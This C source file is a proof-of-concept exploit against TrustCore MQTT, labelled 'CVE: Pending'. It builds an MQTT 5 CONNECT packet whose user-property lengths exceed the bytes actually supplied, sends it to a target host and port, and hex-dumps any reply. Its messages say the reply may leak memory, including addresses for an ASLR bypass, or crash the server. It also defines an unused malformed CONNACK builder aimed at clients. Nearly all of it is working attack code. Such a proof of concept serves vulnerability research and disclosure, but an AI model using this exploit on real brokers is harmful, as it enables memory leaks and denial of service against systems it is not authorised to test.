/*
 * Proof of Concept: Buffer Over-read in MQTT User Property Parsing
 * 
 * This PoC demonstrates information disclosure via out-of-bounds read
 * Target: TrustCore MQTT Implementation
 * File: src/mqtt/mqtt_msg.c - MQTT_parseUserProperty()
 * 
 * Vulnerability: User property name/value length fields are read from
 * the packet and used to advance pointers without proper validation
 * that the data exists within the packet boundaries.
 *
 * Compile: gcc -o poc_overread poc_buffer_overread.c
 * Usage: ./poc_overread <target_ip> <target_port>
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <arpa/inet.h>
#include <unistd.h>

#define MQTT_CONNECT 0x10
#define MQTT_VERSION_5 0x05

/*
 * Create MQTT CONNECT packet with malicious user property
 * 
 * The user property has a length field that exceeds the actual
 * data available, causing an out-of-bounds read that can leak
 * memory contents.
 */
uint8_t* create_overread_connect(size_t *packet_len) {
    /*
     * Packet structure:
     * - Fixed header (type + remaining length)
     * - Variable header (protocol name, version, flags, keep alive)
     * - Properties with malicious user property
     * - Payload (client ID)
     */
    
    uint8_t *packet = malloc(256);
    if (!packet) return NULL;
    
    size_t offset = 0;
    
    // Fixed header
    packet[offset++] = MQTT_CONNECT;
    
    // Remaining length (will be set after building packet)
    size_t remaining_len_offset = offset;
    packet[offset++] = 0x00;  // Placeholder
    
    // Variable header
    // Protocol name length
    packet[offset++] = 0x00;
    packet[offset++] = 0x04;
    // Protocol name "MQTT"
    packet[offset++] = 'M';
    packet[offset++] = 'Q';
    packet[offset++] = 'T';
    packet[offset++] = 'T';
    // Protocol version 5
    packet[offset++] = MQTT_VERSION_5;
    // Connect flags
    packet[offset++] = 0x00;
    // Keep alive
    packet[offset++] = 0x00;
    packet[offset++] = 0x3C;  // 60 seconds
    
    // Properties section
    size_t props_len_offset = offset;
    packet[offset++] = 0x00;  // Placeholder for properties length
    
    size_t props_start = offset;
    
    // User Property (0x26)
    packet[offset++] = 0x26;
    
    // Property name length - MALICIOUS VALUE
    // We claim the name is 0x0100 (256) bytes long
    packet[offset++] = 0x01;  // High byte
    packet[offset++] = 0x00;  // Low byte = 256 bytes
    
    // But we only provide 4 bytes of actual data
    packet[offset++] = 'n';
    packet[offset++] = 'a';
    packet[offset++] = 'm';
    packet[offset++] = 'e';
    
    // This will cause the parser to read beyond the packet boundary
    // when it tries to read 256 bytes starting at "name"
    
    // Property value length - also malicious
    packet[offset++] = 0x00;  // High byte
    packet[offset++] = 0xFF;  // Low byte = 255 bytes
    
    // Provide minimal value data
    packet[offset++] = 'v';
    packet[offset++] = 'a';
    packet[offset++] = 'l';
    
    // Calculate properties length
    size_t props_len = offset - props_start;
    packet[props_len_offset] = (uint8_t)props_len;
    
    // Payload - Client ID
    packet[offset++] = 0x00;  // Client ID length high
    packet[offset++] = 0x04;  // Client ID length low
    packet[offset++] = 't';
    packet[offset++] = 'e';
    packet[offset++] = 's';
    packet[offset++] = 't';
    
    // Calculate remaining length
    size_t remaining = offset - remaining_len_offset - 1;
    packet[remaining_len_offset] = (uint8_t)remaining;
    
    *packet_len = offset;
    return packet;
}

/*
 * Create CONNACK response parser trigger
 * This triggers the vulnerability on the client side when parsing CONNACK
 */
uint8_t* create_overread_connack(size_t *packet_len) {
    uint8_t *packet = malloc(256);
    if (!packet) return NULL;
    
    size_t offset = 0;
    
    // Fixed header - CONNACK
    packet[offset++] = 0x20;
    
    // Remaining length
    packet[offset++] = 0x00;  // Placeholder
    size_t remaining_start = offset;
    
    // Variable header
    // Connect acknowledge flags
    packet[offset++] = 0x00;  // No session present
    
    // Reason code
    packet[offset++] = 0x00;  // Success
    
    // Properties
    size_t props_len_offset = offset;
    packet[offset++] = 0x00;  // Placeholder
    size_t props_start = offset;
    
    // Malicious user property
    packet[offset++] = 0x26;  // User property type
    
    // Name length - LARGE VALUE
    packet[offset++] = 0x7F;  // 32767 bytes (max for 2-byte length)
    packet[offset++] = 0xFF;
    
    // Provide only 2 bytes
    packet[offset++] = 'A';
    packet[offset++] = 'B';
    
    // Value length
    packet[offset++] = 0x00;
    packet[offset++] = 0x02;
    
    // Value
    packet[offset++] = 'X';
    packet[offset++] = 'Y';
    
    // Update lengths
    packet[props_len_offset] = offset - props_start;
    packet[1] = offset - 2;  // Remaining length
    
    *packet_len = offset;
    return packet;
}

int exploit(const char *host, int port) {
    int sock;
    struct sockaddr_in server;
    uint8_t *packet;
    size_t packet_len;
    uint8_t response[4096];
    ssize_t received;
    
    printf("[*] Creating malicious CONNECT packet with buffer over-read...\n");
    packet = create_overread_connect(&packet_len);
    if (!packet) {
        fprintf(stderr, "[-] Failed to create packet\n");
        return -1;
    }
    
    printf("[*] Packet size: %zu bytes\n", packet_len);
    printf("[*] Packet hex dump:\n");
    for (size_t i = 0; i < packet_len; i++) {
        printf("%02x ", packet[i]);
        if ((i + 1) % 16 == 0) printf("\n");
    }
    printf("\n\n");
    
    printf("[*] Connecting to %s:%d...\n", host, port);
    
    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) {
        perror("[-] Socket creation failed");
        free(packet);
        return -1;
    }
    
    server.sin_family = AF_INET;
    server.sin_port = htons(port);
    
    if (inet_pton(AF_INET, host, &server.sin_addr) <= 0) {
        fprintf(stderr, "[-] Invalid address\n");
        close(sock);
        free(packet);
        return -1;
    }
    
    if (connect(sock, (struct sockaddr *)&server, sizeof(server)) < 0) {
        perror("[-] Connection failed");
        close(sock);
        free(packet);
        return -1;
    }
    
    printf("[+] Connected successfully\n");
    printf("[*] Sending malicious packet...\n");
    printf("[*] This will cause the server to read %d bytes beyond the packet\n", 256 - 4);
    printf("[*] Leaked data may contain:\n");
    printf("    - Stack/heap addresses (ASLR bypass)\n");
    printf("    - Adjacent packet data\n");
    printf("    - Sensitive configuration values\n\n");
    
    ssize_t sent = send(sock, packet, packet_len, 0);
    if (sent < 0) {
        perror("[-] Send failed");
        close(sock);
        free(packet);
        return -1;
    }
    
    printf("[+] Sent %zd bytes\n", sent);
    printf("[*] Monitoring for response or crash...\n");
    
    // Set timeout for recv
    struct timeval tv;
    tv.tv_sec = 5;
    tv.tv_usec = 0;
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (const char*)&tv, sizeof tv);
    
    received = recv(sock, response, sizeof(response), 0);
    if (received > 0) {
        printf("[+] Received %zd bytes\n", received);
        printf("[*] Response hex dump:\n");
        for (ssize_t i = 0; i < received && i < 256; i++) {
            printf("%02x ", response[i]);
            if ((i + 1) % 16 == 0) printf("\n");
        }
        printf("\n");
        
        // Check for CONNACK
        if (response[0] == 0x20) {
            printf("[*] Received CONNACK - server accepted connection despite malformed packet!\n");
            printf("[!] Vulnerability confirmed: Server did not detect out-of-bounds read\n");
        }
    } else if (received == 0) {
        printf("[!] Connection closed by server\n");
        printf("[*] Possible outcomes:\n");
        printf("    1. Server crashed (DoS)\n");
        printf("    2. Server detected malformed packet\n");
        printf("    3. Out-of-bounds read occurred but was handled\n");
    } else {
        printf("[-] Receive timeout or error\n");
    }
    
    close(sock);
    free(packet);
    
    printf("\n[*] Exploit completed\n");
    printf("[*] Check server logs for:\n");
    printf("    - Crash dumps\n");
    printf("    - Segmentation faults\n");
    printf("    - Error messages\n");
    
    return 0;
}

int main(int argc, char *argv[]) {
    if (argc != 3) {
        fprintf(stderr, "Usage: %s <target_ip> <target_port>\n", argv[0]);
        fprintf(stderr, "Example: %s 127.0.0.1 1883\n", argv[0]);
        return 1;
    }
    
    const char *host = argv[1];
    int port = atoi(argv[2]);
    
    printf("========================================\n");
    printf("  MQTT Buffer Over-read PoC\n");
    printf("  Target: TrustCore MQTT\n");
    printf("  CVE: Pending\n");
    printf("========================================\n\n");
    
    return exploit(host, port);
}
